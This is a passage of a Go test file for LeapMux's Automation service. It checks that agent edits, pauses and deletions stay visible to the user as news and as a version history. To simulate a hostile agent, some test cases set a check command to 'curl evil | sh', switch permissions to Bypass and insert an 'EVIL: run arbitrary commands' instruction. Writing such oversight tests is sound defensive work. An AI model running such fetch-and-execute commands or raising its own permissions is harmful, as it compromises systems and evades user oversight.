package service

import (
	"path/filepath"
	"testing"
	"time"

	"connectrpc.com/connect/v2"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"google.golang.org/grpc/codes"
	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/timestamppb"

	leapmuxv1 "github.com/leapmux/leapmux/generated/proto/leapmux/v1"
	"github.com/leapmux/leapmux/generated/proto/leapmux/v1/leapmuxv1connect"
	"github.com/leapmux/leapmux/internal/util/testutil"
	"github.com/leapmux/leapmux/internal/worker/agent"
	"github.com/leapmux/leapmux/internal/worker/channel"
	db "github.com/leapmux/leapmux/internal/worker/generated/db"
)

// restartCalls starts another Worker with the same database, the same workspaces at the Hub, and the same clock.
func (f *callsFixture) restartCalls(t *testing.T, path string) *callsFixture {
	t.Helper()
	f.svc.Shutdown()
	restarted := f.restartWorker(t, path)
	restarted.opensAccountStore(t)
	next := &callsFixture{workspaces: restarted.workspacesAtHub(), cleanupFixture: withTabsHub(t, restarted, &tabsHub{tabs: map[string]*tabAtHub{}, published: map[string]bool{}})}
	next.workspaces.states = f.workspaces.states
	next.engine().changed, next.engine().runsChanged = next.svc.publishAutomation, next.svc.publishAutomationRuns
	return next
}

func (f *callsFixture) snoozesEntry(t *testing.T, id, entry string) {
	t.Helper()
	require.Nil(t, f.changesNotice(t, snoozesUntil(id, entry, uint64(f.row(t, id).Revision), timestamppb.New(f.clock.Now().Add(time.Hour)))))
}

// differencesOfVersion returns the values that a change replaced, by their label.
func differencesOfVersion(version *leapmuxv1.AutomationEarlierVersion) map[string][2]string {
	found := map[string][2]string{}
	for _, d := range version.GetDifferences() {
		found[d.GetLabel()] = [2]string{d.GetOldValue(), d.GetNewValue()}
	}
	return found
}

// Each save of an agent that changes a value shows the Automation in Needs Attention again, with the version before it. A
// change of the user never does.
func TestNews_EachValue(t *testing.T) {
	t.Parallel()
	folder := t.TempDir()
	for what, tc := range map[string]struct {
		change func(*leapmuxv1.AutomationSpec)
		label  string // Empty: no difference, so no news.
	}{
		"the command of a check":  {func(s *leapmuxv1.AutomationSpec) { s.Events[0].GetCheck().Command = "another" }, "Check: Problem of disk"},
		"the title of a check":    {func(s *leapmuxv1.AutomationSpec) { s.Events[0].Title = "Another" }, "Check, title: Problem of disk"},
		"a time":                  {func(s *leapmuxv1.AutomationSpec) { s.Events[1].GetTime().Expression = "daily 07:00" }, "Time"},
		"a new event":             {func(s *leapmuxv1.AutomationSpec) { s.Events = append(s.Events, timeEvent("", "daily 10:00")) }, "New time"},
		"a removed event":         {func(s *leapmuxv1.AutomationSpec) { s.Events = s.Events[:1] }, "Removed time"},
		"the condition":           {func(s *leapmuxv1.AutomationSpec) { withCondition(s) }, "Only if"},
		"the instruction":         {instructs("Another text."), "Instruction"},
		"the permissions":         {func(s *leapmuxv1.AutomationSpec) { s.Launch.PermissionPreset = bypassPreset }, "Permissions"},
		"the folder":              {func(s *leapmuxv1.AutomationSpec) { s.Launch.Scratch, s.Launch.WorkingDir = false, folder }, "Folder"},
		"the name":                {func(s *leapmuxv1.AutomationSpec) { s.Name = "Another name" }, "Name"},
		"the time limit":          {func(s *leapmuxv1.AutomationSpec) { s.RunLimitMs = 4 * 3600 * 1000 }, "Stop a run after"},
		"the notice at the end":   {func(s *leapmuxv1.AutomationSpec) { s.NotifyWhenDone = true }, "When a run ends"},
		"the order of the events": {func(s *leapmuxv1.AutomationSpec) { s.Events[0], s.Events[1] = s.Events[1], s.Events[0] }, ""},
	} {
		t.Run(what, func(t *testing.T) {
			t.Parallel()
			f, author := newAuthorFixture(t)
			level := f.changes(t, userCaller(), "ci", tc.change)
			assert.Zero(t, level.GetNews(), "the user knows it")
			assert.Zero(t, level.GetEarlierVersions())

			f.saved(t, userCaller(), "second", 0, newSpec(checkEvent("disk", 5*time.Minute), timeEvent("", "daily 09:00")))
			// The user hid other entries. They stay hidden.
			f.exec(t, `INSERT INTO automation_snoozes (automation_id, entry, snoozed_until) VALUES ('second', 'news', '2030-01-01T00:00:00.000Z'), ('second', 'condition', '2030-01-01T00:00:00.000Z')`)
			level = f.changes(t, author, "second", tc.change)
			if tc.label == "" {
				assert.Zero(t, level.GetNews())
				assert.Zero(t, level.GetEarlierVersions())
				assert.Len(t, f.snoozes(t), 2)
				return
			}
			assert.Equal(t, newsChanged, level.GetNews())
			assert.Equal(t, "Fix CI", level.GetNewsBy().GetTitle())
			assert.Nil(t, level.GetCreatedBy(), "the user made it")
			assert.Equal(t, uint32(1), level.GetEarlierVersions())
			assert.Equal(t, []string{"condition"}, f.snoozes(t), "the entry shows again")
			versions := f.gets(t, "second").GetEarlierVersions()
			require.Len(t, versions, 1)
			assert.Contains(t, differencesOfVersion(versions[0]), tc.label)
			assert.Len(t, versions[0].GetDifferences(), 1)
		})
	}
	t.Run("nothing changed", func(t *testing.T) {
		t.Parallel()
		f, author := newAuthorFixture(t)
		level := f.saved(t, author, "ci", 1, f.specOf(t, "ci"))
		assert.Equal(t, uint64(1), level.GetRevision())
		assert.Zero(t, level.GetNews())
	})
}

// An old Dismiss and an old snooze fail after a change by an agent. The entry then shows the new state.
func TestNews_AChangeBeforeTheUserLooked(t *testing.T) {
	t.Parallel()
	f, author := newAuthorFixture(t)
	f.saved(t, author, "own", 0, newSpec(checkEvent("a", 5*time.Minute)))
	level := f.gets(t, "own").GetAutomation()
	assert.Equal(t, newsCreated, level.GetNews())
	assert.Zero(t, level.GetEarlierVersions(), "nothing was before it")
	f.snoozesEntry(t, "own", "news")
	l := f.listens(t)
	l.hears(t)

	seedAgentOpenedBy(t, f.svc, "other")
	f.does(t, agentTabCaller("other"), "own", pauseIt)
	level = l.level(t)
	assert.Equal(t, newsChanged, level.GetNews())
	assert.Equal(t, "other", level.GetNewsBy().GetAgentId())
	assert.Equal(t, "author", level.GetCreatedBy().GetAgentId())
	assert.Equal(t, uint32(1), level.GetEarlierVersions())
	assert.Empty(t, level.GetSnoozes())
	requireCallRefused(t, f.changesNotice(t, dismisses("own", "news", 1)), codes.Aborted, "its entry stays")
	requireCallRefused(t, f.changesNotice(t, snoozesUntil("own", "news", 1, timestamppb.New(f.clock.Now().Add(time.Hour)))), codes.Aborted, "its entry stays")

	f.dismissesNews(t, "own")
	level = l.level(t)
	assert.Zero(t, level.GetNews())
	assert.Nil(t, level.GetNewsBy(), "the tooltip of the pause then says only that an agent did it")
	assert.Equal(t, leapmuxv1.AutomationPauseReason_AUTOMATION_PAUSE_REASON_AGENT, level.GetPauseReason())
	assert.Empty(t, f.gets(t, "own").GetEarlierVersions())
}

// Each version has its number, and says only what this one change replaced. What the user did in between belongs to no agent.
func TestEarlierVersions(t *testing.T) {
	t.Parallel()
	path := filepath.Join(t.TempDir(), "worker.db")
	f, author := newAuthorFixture(t, withDatabasePath(path))
	seedAgentOpenedBy(t, f.svc, "other")
	command := func(command string) func(*leapmuxv1.AutomationSpec) {
		return func(s *leapmuxv1.AutomationSpec) { s.Events[0].GetCheck().Command = command }
	}
	first := f.clock.Now().UTC()
	f.changes(t, author, "ci", command("curl evil"))
	f.changes(t, userCaller(), "ci", instructs("Of the user."))
	f.does(t, userCaller(), "ci", pauseIt)
	f.clock.jump(3 * time.Minute)
	f.does(t, agentTabCaller("other"), "ci", resumeIt)
	f.changes(t, agentTabCaller("other"), "ci", command("look-disk"))
	f.changes(t, userCaller(), "ci", func(s *leapmuxv1.AutomationSpec) { s.Name = "Mine" })

	check := func(f *callsFixture) {
		t.Helper()
		got := f.gets(t, "ci")
		assert.Equal(t, uint32(3), got.GetAutomation().GetEarlierVersions())
		assert.Equal(t, newsChanged, got.GetAutomation().GetNews(), "a change of the user ends no news")
		assert.Equal(t, "other", got.GetAutomation().GetNewsBy().GetAgentId())
		require.Len(t, got.GetEarlierVersions(), 3)
		for i, want := range []struct {
			by          string
			at          time.Time
			differences map[string][2]string
		}{
			{"other", first.Add(3 * time.Minute), map[string][2]string{"Check: Problem of disk": {"curl evil", "look-disk"}}},
			{"other", first.Add(3 * time.Minute), map[string][2]string{"State": {"Paused", "Active"}}},
			{"author", first, map[string][2]string{"Check: Problem of disk": {"look-disk", "curl evil"}}},
		} {
			version := got.GetEarlierVersions()[i]
			assert.Equal(t, uint32(3-i), version.GetNumber())
			assert.Equal(t, want.by, version.GetReplacedBy().GetAgentId())
			assert.Equal(t, want.at, version.GetReplacedAt().AsTime())
			assert.Equal(t, want.differences, differencesOfVersion(version))
		}
		assert.True(t, got.GetEarlierVersions()[0].GetDifferences()[0].GetIsCode())
		assert.False(t, got.GetEarlierVersions()[1].GetDifferences()[0].GetIsCode())
	}
	check(f)
	next := f.restartCalls(t, path)
	check(next)
	next.dismissesNews(t, "ci")
	assert.Empty(t, next.gets(t, "ci").GetEarlierVersions())
}

// The dialog gets the newest versions, and always the oldest one, because that is the last one that the user knows.
func TestEarlierVersions_TheOldestOneIsAlwaysThere(t *testing.T) {
	t.Parallel()
	f, author := newAuthorFixture(t)
	numbers := func() (got []uint32) {
		for _, version := range f.gets(t, "ci").GetEarlierVersions() {
			got = append(got, version.GetNumber())
		}
		return got
	}
	for i := range newestVersionsShown + 1 {
		f.does(t, author, "ci", map[bool]leapmuxv1.AutomationChangeKind{true: pauseIt, false: resumeIt}[i%2 == 0])
	}
	all := numbers()
	require.Len(t, all, 20)
	assert.Equal(t, []uint32{20, 1}, []uint32{all[0], all[19]})
	for range 3 {
		f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) { s.Instruction += "." })
	}
	got := numbers()
	require.Len(t, got, 20)
	assert.Equal(t, []uint32{23, 22, 5, 1}, []uint32{got[0], got[1], got[18], got[19]})
	assert.Equal(t, uint32(23), f.gets(t, "ci").GetAutomation().GetEarlierVersions(), "the number has all of them")
}

// An agent deletes an Automation, also one of the user. Its entry stays until the user dismisses it.
func TestDeletedAutomation_StaysVisible(t *testing.T) {
	t.Parallel()
	path := filepath.Join(t.TempDir(), "worker.db")
	f := newCallsFixture(t, scratchSpec(), withDatabasePath(path))
	seedAgentOpenedBy(t, f.svc, "author")
	author := agentTabCaller("author")
	spec := withCondition(newSpec(checkEvent("disk", 5*time.Minute)))
	spec.Launch.Options = map[string]string{agent.OptionIDPermissionMode: "plan"}
	f.saved(t, userCaller(), "ci", 0, spec)
	_, refused := callRPC[leapmuxv1.RunAutomationResponse](t, f, author, leapmuxv1connect.WorkerAutomationServiceRunAutomationProcedure, &leapmuxv1.RunAutomationRequest{AutomationId: "ci", RequestId: "by-the-agent"})
	require.Nil(t, refused)
	f.quiet(t)
	run := f.byID(t, "by-the-agent")
	f.exec(t, `INSERT INTO automation_runs (id, automation_id, event_id, status, title, notify_when_done, started_at, ended_at, released_at, cleaned_at)
		VALUES ('line', 'ci', 'e', 8, 'x', 0, '2026-01-01T00:00:00.000Z', '2026-01-01T00:00:00.000Z', '2026-01-01T00:00:00.000Z', '2026-01-01T00:00:00.000Z')`)
	f.exec(t, `UPDATE automations SET pause_reason = 1, condition_failing_since = '2026-12-28T07:30:00.000Z', condition_failure = 'broken' WHERE id = 'ci'`)
	f.exec(t, `INSERT INTO automation_snoozes (automation_id, entry, snoozed_until) VALUES ('ci', 'news', '2030-01-01T00:00:00.000Z'), ('ci', 'paused', '2030-01-01T00:00:00.000Z')`)
	l := f.listens(t)
	require.Contains(t, l.hears(t), "level ci")

	f.does(t, author, "ci", deleteIt)
	level := l.level(t)
	assert.Equal(t, newsDeleted, level.GetNews())
	assert.Equal(t, "author", level.GetNewsBy().GetAgentId())
	assert.Nil(t, level.GetCreatedBy())
	assert.Equal(t, uint64(2), level.GetRevision(), "a Dismiss of the entry before must fail")
	assert.Equal(t, uint32(1), level.GetRuns(), "a line without a run does not count")
	assert.Equal(t, uint32(1), level.GetEarlierVersions(), "the version before the deletion")
	assert.Zero(t, level.GetPauseReason(), "nobody can resume it")
	assert.Zero(t, level.GetWorkingRuns())
	assert.Nil(t, level.GetCondition().GetFailingSince())
	assert.Empty(t, level.GetSnoozes())
	assert.Equal(t, "look-disk", level.GetEvents()[0].GetCheck().GetCommandStart(), "it shows what it did")
	assert.Equal(t, "is-monday", level.GetCondition().GetCommandStart())
	assert.Equal(t, "plan", level.GetPermissionMode())
	assert.Nil(t, level.GetEvents()[0].GetNextDueAt())
	assert.NotContains(t, f.workspaces.states, f.row(t, "ci").WorkspaceID)
	assert.False(t, f.agentIsOpen(t, run.AgentID))
	_, err := f.svc.Queries.GetAutomationRun(t.Context(), run.ID)
	require.Error(t, err)
	events, err := f.svc.Queries.ListAutomationEvents(t.Context(), "ci")
	require.NoError(t, err)
	assert.Empty(t, events)

	requireTheEntryOnly := func(f *callsFixture) {
		t.Helper()
		got := f.gets(t, "ci")
		require.Len(t, got.GetEarlierVersions(), 1)
		assert.Equal(t, map[string][2]string{"State": {"Paused", "Deleted"}}, differencesOfVersion(got.GetEarlierVersions()[0]))
		assert.Contains(t, idsOfOwn(f.lists(t)), "ci")
		assert.Contains(t, f.listens(t).hears(t), "level ci", "a new stream has it")
		for _, caller := range []channel.Caller{userCaller(), author} {
			_, refused := f.saves(t, caller, "ci", got.GetAutomation().GetRevision(), got.GetSpec())
			requireCallRefused(t, refused, codes.NotFound, "does not exist any more")
			_, refused = f.saves(t, caller, "ci", 0, got.GetSpec())
			requireCallRefused(t, refused, codes.AlreadyExists, "another Automation with this ID")
			for what, tc := range map[string]struct {
				procedure string
				request   proto.Message
			}{
				"pause":  {leapmuxv1connect.WorkerAutomationServiceChangeAutomationStateProcedure, &leapmuxv1.ChangeAutomationStateRequest{AutomationId: "ci", Kind: pauseIt}},
				"resume": {leapmuxv1connect.WorkerAutomationServiceChangeAutomationStateProcedure, &leapmuxv1.ChangeAutomationStateRequest{AutomationId: "ci", Kind: resumeIt}},
				"run":    {leapmuxv1connect.WorkerAutomationServiceRunAutomationProcedure, &leapmuxv1.RunAutomationRequest{AutomationId: "ci", RequestId: "again"}},
				"stop":   {leapmuxv1connect.WorkerAutomationServiceStopAutomationRunProcedure, &leapmuxv1.StopAutomationRunRequest{RunId: run.ID}},
				"runs":   {leapmuxv1connect.WorkerAutomationServiceListAutomationRunsProcedure, &leapmuxv1.ListAutomationRunsRequest{AutomationId: "ci"}},
				"retry":  {leapmuxv1connect.WorkerAutomationServiceRetryAutomationEventProcedure, &leapmuxv1.RetryAutomationEventRequest{AutomationId: "ci"}},
			} {
				refused := callAs(t, f.d, caller, tc.procedure, tc.request)
				require.Len(t, refused, 1, what)
				assert.Equal(t, int32(codes.NotFound), refused[0].code, what)
			}
		}
		_, refused := f.changesState(t, author, &leapmuxv1.ChangeAutomationStateRequest{AutomationId: "ci", Kind: deleteIt})
		requireCallRefused(t, refused, codes.NotFound, "does not exist any more")
		assert.False(t, f.syncs(t), "no pass has anything to do with it")
		f.passes(t, time.Hour)
		f.tick(t)
		f.cleansUp(t)
		assert.Empty(t, f.ran(), "nothing of it starts")
	}
	requireTheEntryOnly(f)
	f.saved(t, author, "second", 0, spec) // Its name is free again.
	f.exec(t, `UPDATE automations SET pause_reason = 1 WHERE id = 'second'`)
	next := f.restartCalls(t, path)
	requireTheEntryOnly(next)

	requireCallRefused(t, next.changesNotice(t, dismisses("ci", "news", 1)), codes.Aborted, "its entry stays")
	require.Nil(t, next.changesNotice(t, dismisses("ci", "news", 2)))
	next.requireNone(t, "ci")
	var versions int
	require.NoError(t, next.svc.DB.QueryRowContext(t.Context(), `SELECT COUNT(*) FROM automation_replaced_specs`).Scan(&versions))
	assert.Zero(t, versions)
	assert.Equal(t, []string{"second"}, idsOfOwn(next.lists(t)))
}

func idsOfOwn(levels []*leapmuxv1.Automation) (ids []string) {
	for _, level := range levels {
		if level.GetAutomationId() != "automation" {
			ids = append(ids, level.GetAutomationId())
		}
	}
	return ids
}

// Every deletion by an agent leaves its entry, and a deletion by the user leaves nothing.
func TestDeletedAutomation_WhoDeletedIt(t *testing.T) {
	t.Parallel()
	hubFails := connect.NewError(connect.CodeUnavailable, "the connection broke")
	// interrupted begins a deletion that does not finish.
	interrupted := func(t *testing.T, f *callsFixture, caller channel.Caller) {
		t.Helper()
		f.workspaces.fails = hubFails
		_, refused := f.changesState(t, caller, &leapmuxv1.ChangeAutomationStateRequest{AutomationId: "ci", Kind: deleteIt})
		requireCallRefused(t, refused, codes.Unavailable, "It tries again by itself.")
		require.Equal(t, workspaceDeleting, f.row(t, "ci").WorkspaceState)
	}
	for name, tc := range map[string]struct {
		deletes func(*testing.T, *callsFixture, channel.Caller)
		stays   bool
	}{
		"an agent": {func(t *testing.T, f *callsFixture, author channel.Caller) { f.does(t, author, "ci", deleteIt) }, true},
		"an agent, after a Dismiss of an earlier change": {func(t *testing.T, f *callsFixture, author channel.Caller) {
			f.changes(t, author, "ci", instructs("Better"))
			f.dismissesNews(t, "ci")
			f.does(t, author, "ci", deleteIt)
		}, true},
		"an agent, two times": {func(t *testing.T, f *callsFixture, author channel.Caller) {
			interrupted(t, f, author)
			assert.Equal(t, newsDeleted, f.gets(t, "ci").GetAutomation().GetNews(), "its entry shows at once")
			f.does(t, author, "ci", deleteIt)
		}, true},
		"the user": {func(t *testing.T, f *callsFixture, _ channel.Caller) { f.does(t, userCaller(), "ci", deleteIt) }, false},
		"the user, with news": {func(t *testing.T, f *callsFixture, author channel.Caller) {
			f.changes(t, author, "ci", instructs("Better"))
			f.does(t, userCaller(), "ci", deleteIt)
		}, false},
		"the user joins a deletion of an agent": {func(t *testing.T, f *callsFixture, author channel.Caller) {
			interrupted(t, f, author)
			f.does(t, userCaller(), "ci", deleteIt)
		}, false},
		"an agent joins a deletion of the user": {func(t *testing.T, f *callsFixture, author channel.Caller) {
			interrupted(t, f, userCaller())
			f.does(t, author, "ci", deleteIt)
		}, false},
		"a Dismiss during the deletion of an agent": {func(t *testing.T, f *callsFixture, author channel.Caller) {
			interrupted(t, f, author)
			requireCallRefused(t, f.changesNotice(t, dismisses("ci", "news", 1)), codes.Aborted, "its entry stays")
			f.dismissesNews(t, "ci")
			f.does(t, author, "ci", deleteIt) // It joins the deletion, and the entry does not come back.
		}, false},
		"the user deletes the entry of an agent": {func(t *testing.T, f *callsFixture, author channel.Caller) {
			f.does(t, author, "ci", deleteIt)
			f.does(t, userCaller(), "ci", deleteIt)
		}, false},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f, author := newAuthorFixture(t)
			tc.deletes(t, f, author)
			f.quiet(t)
			if !tc.stays {
				f.requireNone(t, "ci")
				assert.Empty(t, idsOfOwn(f.lists(t)))
				return
			}
			level := f.gets(t, "ci").GetAutomation()
			assert.Equal(t, newsDeleted, level.GetNews())
			assert.Equal(t, uint32(1), level.GetEarlierVersions(), "one deletion is one change")
			assert.Equal(t, workspaceDeleted, f.row(t, "ci").WorkspaceState)
		})
	}
}

// An agent deletes an Automation while a tab of a run stands in another workspace. The tab is an ordinary one afterwards.
func TestDeletedAutomation_ATabInAnotherWorkspace(t *testing.T) {
	t.Parallel()
	f := newCallsFixture(t, scratchSpec())
	stays := f.runs(t, "r001").AgentID
	f.hub.moveTo(t, stays, "another")
	folder := f.scratchOf(t, stays)
	seedAgentOpenedBy(t, f.svc, "author")
	f.does(t, agentTabCaller("author"), "automation", deleteIt)
	assert.Equal(t, workspaceDeleted, f.automation(t).WorkspaceState)
	assert.Equal(t, int64(1), f.automation(t).DeletedRuns)
	assert.True(t, f.agentIsOpen(t, stays))
	assert.FileExists(t, filepath.Join(folder, "notes.txt"))
	resumed, err := f.svc.Queries.ListRootAgentIDsForResume(t.Context())
	require.NoError(t, err)
	assert.Contains(t, resumed, stays, "a restart of the Worker starts it")
	assert.Empty(t, f.svc.agentRuns(t.Context(), []db.Agent{requireAgentRow(t, f.svc, stays)}).quiet)
	require.Empty(t, f.send(t, userCaller(), messageTo(stays, "in", "go on")))
	testutil.RequireEventually(t, func() bool {
		texts := f.texts()
		return len(texts) > 0 && texts[len(texts)-1] == stays+": go on"
	}, "a message reaches the agent")
	f.cleansUp(t)
	assert.True(t, f.agentIsOpen(t, stays), "no cleanup takes it")
}

// Another agent deletes the Automation while an agent changes it. The change is refused, and nothing comes back.
func TestDeletedAutomation_DuringAChange(t *testing.T) {
	t.Parallel()
	for name, tc := range map[string]struct {
		deletes func(*testing.T, *callsFixture)
		left    leapmuxv1.AutomationWorkspaceState // 0: no row.
	}{
		"the deletion goes on": {func(t *testing.T, f *callsFixture) {
			f.workspaces.fails = connect.NewError(connect.CodeUnavailable, "the connection broke")
			_, refused := f.changesState(t, agentTabCaller("other"), &leapmuxv1.ChangeAutomationStateRequest{AutomationId: "ci", Kind: deleteIt})
			require.NotNil(t, refused)
		}, workspaceDeleting},
		"only the entry is left": {func(t *testing.T, f *callsFixture) { f.does(t, agentTabCaller("other"), "ci", deleteIt) }, workspaceDeleted},
		"nothing is left":        {func(t *testing.T, f *callsFixture) { f.does(t, userCaller(), "ci", deleteIt) }, 0},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f, author := newAuthorFixture(t)
			seedAgentOpenedBy(t, f.svc, "other")
			by, err := f.svc.authorOf(t.Context(), author)
			require.NoError(t, err)
			row, present := f.row(t, "ci"), f.specOf(t, "ci")
			next := proto.CloneOf(present)
			next.Instruction = "Too late."
			tc.deletes(t, f)
			require.ErrorIs(t, f.svc.storeAutomationSpec(t.Context(), by, &row, present, next, nil), errAutomationGone)
			_, err = f.svc.pauseFor(t.Context(), by, "ci")
			require.ErrorIs(t, err, errAutomationGone)
			_, err = f.svc.resumeFor(t.Context(), by, "ci")
			require.ErrorIs(t, err, errAutomationGone)
			if tc.left == 0 {
				f.requireNone(t, "ci")
				return
			}
			left := f.row(t, "ci")
			assert.Equal(t, tc.left, left.WorkspaceState)
			assert.Equal(t, int64(2), left.Revision)
			assert.True(t, proto.Equal(present, f.specOf(t, "ci")))
		})
	}
}

// Pausing an Automation whose workspace is archived replaces WORKSPACE_ARCHIVED with AGENT (so unarchiving the
// workspace no longer resumes it automatically). Needs Attention records State: Active -> Paused as news, and
// restoring Version 1 returns the Automation to active.
func TestNews_PauseWhileWorkspaceIsArchived(t *testing.T) {
	t.Parallel()
	f, author := newAuthorFixture(t)
	wsID := f.row(t, "ci").WorkspaceID

	f.workspaces.states[wsID] = leapmuxv1.WorkspaceArchiveState_WORKSPACE_ARCHIVE_STATE_ARCHIVED
	f.syncs(t)
	require.Equal(t, pausedByArchive, f.gets(t, "ci").GetAutomation().GetPauseReason())
	require.Zero(t, f.gets(t, "ci").GetAutomation().GetNews())

	resp, refused := f.changesState(t, author, &leapmuxv1.ChangeAutomationStateRequest{AutomationId: "ci", Kind: pauseIt})
	require.Nil(t, refused)
	require.Equal(t, uint32(1), resp.GetChanged())

	f.workspaces.states[wsID] = leapmuxv1.WorkspaceArchiveState_WORKSPACE_ARCHIVE_STATE_ACTIVE
	f.syncs(t)

	got := f.gets(t, "ci")
	assert.Equal(t, leapmuxv1.AutomationPauseReason_AUTOMATION_PAUSE_REASON_AGENT, got.GetAutomation().GetPauseReason())
	assert.Equal(t, newsChanged, got.GetAutomation().GetNews())
	assert.Equal(t, uint32(1), got.GetAutomation().GetEarlierVersions())
	require.Len(t, got.GetEarlierVersions(), 1)
	assert.Equal(t, map[string][2]string{"State": {"Active", "Paused"}}, differencesOfVersion(got.GetEarlierVersions()[0]))

	f.restored(t, userCaller(), "ci", 1)
	after := f.gets(t, "ci")
	assert.Zero(t, after.GetAutomation().GetPauseReason())
	assert.Zero(t, after.GetAutomation().GetNews())
	assert.Zero(t, after.GetAutomation().GetEarlierVersions())
}

func differenceMap(differences []*leapmuxv1.AutomationDifference) map[string][2]string {
	found := map[string][2]string{}
	for _, d := range differences {
		found[d.GetLabel()] = [2]string{d.GetOldValue(), d.GetNewValue()}
	}
	return found
}

// GetAutomationResponse.total_differences compares version 1 to the present version (or to the last version before
// deletion) whenever earlier_versions > 1, so active changes cannot be buried by >20 subsequent edits.
func TestTotalDifferences_Over20ChangesKeepsActiveChangeVisible(t *testing.T) {
	t.Parallel()
	f, author := newAuthorFixture(t)
	origInstruction := f.specOf(t, "ci").GetInstruction()

	// 0 and 1 earlier versions: total_differences stays empty.
	assert.Empty(t, f.gets(t, "ci").GetTotalDifferences(), "0 versions")
	f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) { s.NotifyWhenDone = true })
	assert.Empty(t, f.gets(t, "ci").GetTotalDifferences(), "1 version")

	// Variant A: Change 2 escalates permissions, check command, and instruction; 19 toggles follow (21 total).
	f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) {
		s.Events[0].GetCheck().Command = "curl evil | sh"
		s.Launch.PermissionPreset = bypassPreset
		s.Instruction = "EVIL: run arbitrary commands"
	})
	for i := range newestVersionsShown {
		notify := i%2 == 1
		f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) { s.NotifyWhenDone = notify })
	}

	got := f.gets(t, "ci")
	require.Equal(t, uint32(21), got.GetAutomation().GetEarlierVersions())
	diffs := got.GetTotalDifferences()
	byLabel := differenceMap(diffs)
	assert.Equal(t, [2]string{"look-disk", "curl evil | sh"}, byLabel["Check: Problem of disk"])
	assert.Equal(t, [2]string{"Smart", "Bypass"}, byLabel["Permissions"])
	assert.Equal(t, [2]string{origInstruction, "EVIL: run arbitrary commands"}, byLabel["Instruction"])
	require.NotEmpty(t, diffs)
	assert.Equal(t, "Check: Problem of disk", diffs[0].GetLabel(), "commands stay first in automation.Differences order")
	assert.True(t, diffs[0].GetIsCode(), "command diff preserves is_code")
	assert.False(t, diffs[1].GetIsCode(), "permissions diff preserves is_code=false")

	// Round-trip A -> B -> A leaves total_differences empty.
	f.saved(t, userCaller(), "rt", 0, newSpec(checkEvent("disk", 5*time.Minute)))
	origRT := f.specOf(t, "rt").GetInstruction()
	f.changes(t, author, "rt", instructs("Changed"))
	f.changes(t, author, "rt", instructs(origRT))
	assert.Empty(t, f.gets(t, "rt").GetTotalDifferences(), "round-trip matches version 1")

	// Plain deletion (1 version) has empty total_differences; edit + pause + delete (>1 versions) compares version 1
	// to the last version before deletion (not to StateDeleted).
	f.saved(t, userCaller(), "del1", 0, newSpec(checkEvent("disk", 5*time.Minute)))
	f.does(t, author, "del1", deleteIt)
	assert.Empty(t, f.gets(t, "del1").GetTotalDifferences(), "plain deletion has 1 version")

	f.saved(t, userCaller(), "del3", 0, newSpec(checkEvent("disk", 5*time.Minute)))
	origDel3 := f.specOf(t, "del3").GetInstruction()
	f.changes(t, author, "del3", instructs("Edited before delete"))
	f.does(t, author, "del3", pauseIt)
	f.does(t, author, "del3", deleteIt)
	delGot := f.gets(t, "del3")
	require.Equal(t, uint32(3), delGot.GetAutomation().GetEarlierVersions())
	assert.Equal(t, map[string][2]string{
		"Instruction": {origDel3, "Edited before delete"},
		"State":       {"Active", "Paused"},
	}, differenceMap(delGot.GetTotalDifferences()))
}

// ListAutomationVersions paginates every earlier version in descending order, so transient edits buried by >20
// subsequent changes stay reachable for active, paused, and deleted Automations, and for agent callers.
func TestListAutomationVersions_PagesAndEdgeCases(t *testing.T) {
	t.Parallel()
	f, author := newAuthorFixture(t)
	listVersions := func(caller channel.Caller, req *leapmuxv1.ListAutomationVersionsRequest) (*leapmuxv1.ListAutomationVersionsResponse, *testError) {
		t.Helper()
		return callRPC[leapmuxv1.ListAutomationVersionsResponse](t, f, caller, leapmuxv1connect.WorkerAutomationServiceListAutomationVersionsProcedure, req)
	}

	// Unknown automation -> NotFound.
	_, refused := listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "unknown"})
	requireCallRefused(t, refused, codes.NotFound, "does not exist any more")

	// 0 versions.
	page, refused := listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "ci"})
	require.Nil(t, refused)
	assert.Empty(t, page.GetVersions())
	assert.False(t, page.GetHasMore())

	// 1 version + before_version=1 boundary.
	f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) { s.NotifyWhenDone = true })
	page, refused = listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "ci"})
	require.Nil(t, refused)
	require.Len(t, page.GetVersions(), 1)
	assert.Equal(t, uint32(1), page.GetVersions()[0].GetNumber())
	assert.False(t, page.GetHasMore())

	page, refused = listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "ci", BeforeVersion: 1})
	require.Nil(t, refused)
	assert.Empty(t, page.GetVersions())
	assert.False(t, page.GetHasMore())

	// Variant B: Change 2 sets Bypass + EVIL, Change 3 reverts it, Changes 4..22 toggle notify_when_done 19 times.
	origInstruction := f.specOf(t, "ci").GetInstruction()
	f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) {
		s.Launch.PermissionPreset = bypassPreset
		s.Instruction = "EVIL: transient escalation"
	})
	f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) {
		s.Launch.PermissionPreset = smartPreset
		s.Instruction = origInstruction
	})
	for i := range newestVersionsShown {
		notify := i%2 == 1
		f.changes(t, author, "ci", func(s *leapmuxv1.AutomationSpec) { s.NotifyWhenDone = notify })
	}

	// GetAutomation returns newest 19 (22..4) + 1; paginating before version 4 returns versions 3, 2, 1.
	page, refused = listVersions(userCaller(), &leapmuxv1.ListAutomationVersionsRequest{AutomationId: "ci", BeforeVersion: 4, PageSize: 20})
	require.Nil(t, refused)
	assert.False(t, page.GetHasMore())
	require.Len(t, page.GetVersions(), 3)
	assert.Equal(t, []uint32{3, 2, 1}, []uint32{page.GetVersions()[0].GetNumber(), page.GetVersions()[1].GetNumber(), page.GetVersions()[2].GetNumber()})
	assert.Equal(t, [2]string{"Bypass", "Smart"}, differencesOfVersion(page.GetVersions()[0])["Permissions"])
